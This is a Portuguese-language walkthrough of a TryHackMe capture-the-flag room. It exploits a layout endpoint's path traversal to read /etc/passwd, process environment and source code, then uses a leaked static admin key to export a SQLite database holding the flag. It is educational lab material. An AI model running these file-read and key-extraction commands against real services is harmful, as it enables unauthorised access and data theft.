# Valenfind

Na sala [Valenfind](https://tryhackme.com/room/lafb2026e10), um endpoint que carrega layouts aceita caminhos absolutos do sistema de arquivos. A leitura do código da aplicação revela uma chave administrativa estática. Com ela, é possível exportar o banco SQLite e localizar a flag no perfil de `cupid`.

Inicie a **Lab Machine** e use uma Kali conectada à VPN do TryHackMe ou a AttackBox. Substitua o IP da sua instância:

```bash
export TARGET='IP_DA_LAB_MACHINE'
curl -I "http://$TARGET:5000/"
```

O serviço web responde na porta 5000. A aplicação oferece cadastro, autenticação e perfis. Ao examinar a página de perfil, observe a chamada JavaScript ao endpoint `/api/fetch_layout?layout=...`, usada para carregar um tema de interface.

## 1. Confirmar a leitura indevida de arquivos

Passe um caminho absoluto conhecido ao parâmetro `layout`:

```bash
curl -iG "http://$TARGET:5000/api/fetch_layout" \
  --data-urlencode 'layout=/etc/passwd'
```

O retorno `200 OK` contendo entradas como `root:x:0:0` confirma que o endpoint lê arquivos fora do diretório de layouts. Em seguida, consulte o comando do processo e seu ambiente para localizar a aplicação:

```bash
curl -sG "http://$TARGET:5000/api/fetch_layout" \
  --data-urlencode 'layout=/proc/self/cmdline' | tr '\0' '\n'

curl -sG "http://$TARGET:5000/api/fetch_layout" \
  --data-urlencode 'layout=/proc/self/environ' | tr '\0' '\n'
```

Na instância investigada, a linha de comando apontou para `/opt/Valenfind/app.py`. O processo era executado por `root` no serviço `valenfind.service`.

## 2. Ler o código e encontrar a exportação administrativa

Use o mesmo endpoint para ler `app.py`:

```bash
curl -sG "http://$TARGET:5000/api/fetch_layout" \
  --data-urlencode 'layout=/opt/Valenfind/app.py' -o /tmp/valenfind_app.py

grep -n -E 'ADMIN_API_KEY|export_db|X-Valentine-Token|DATABASE' \
  /tmp/valenfind_app.py
```

O código define a constante `ADMIN_API_KEY` e a rota `/api/admin/export_db`. Essa rota compara o cabeçalho `X-Valentine-Token` com a constante; quando coincidem, devolve o arquivo `cupid.db`. O endpoint de layouts bloqueia alguns nomes de banco, mas não impede a leitura do código que contém a chave.

## 3. Exportar e consultar o banco

Extraia a chave do arquivo lido e use-a apenas contra a instância desta sala:

```bash
TOKEN=$(sed -n 's/^ADMIN_API_KEY = "\([^"]*\)"/\1/p' /tmp/valenfind_app.py)
curl -s -H "X-Valentine-Token: $TOKEN" \
  "http://$TARGET:5000/api/admin/export_db" -o /tmp/valenfind_leak.db

file /tmp/valenfind_leak.db
sqlite3 /tmp/valenfind_leak.db '.tables'
sqlite3 /tmp/valenfind_leak.db \
  "SELECT username, address FROM users WHERE username = 'cupid';"
```

O arquivo deve ser reconhecido como banco **SQLite format 3**. Na tabela `users`, o campo `address` de `cupid` contém a flag. Insira o valor exibido na tarefa do TryHackMe.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Flag final | `THM{v1b...}` |

## Arquivos auxiliares

Este guia não exige arquivos auxiliares do repositório.
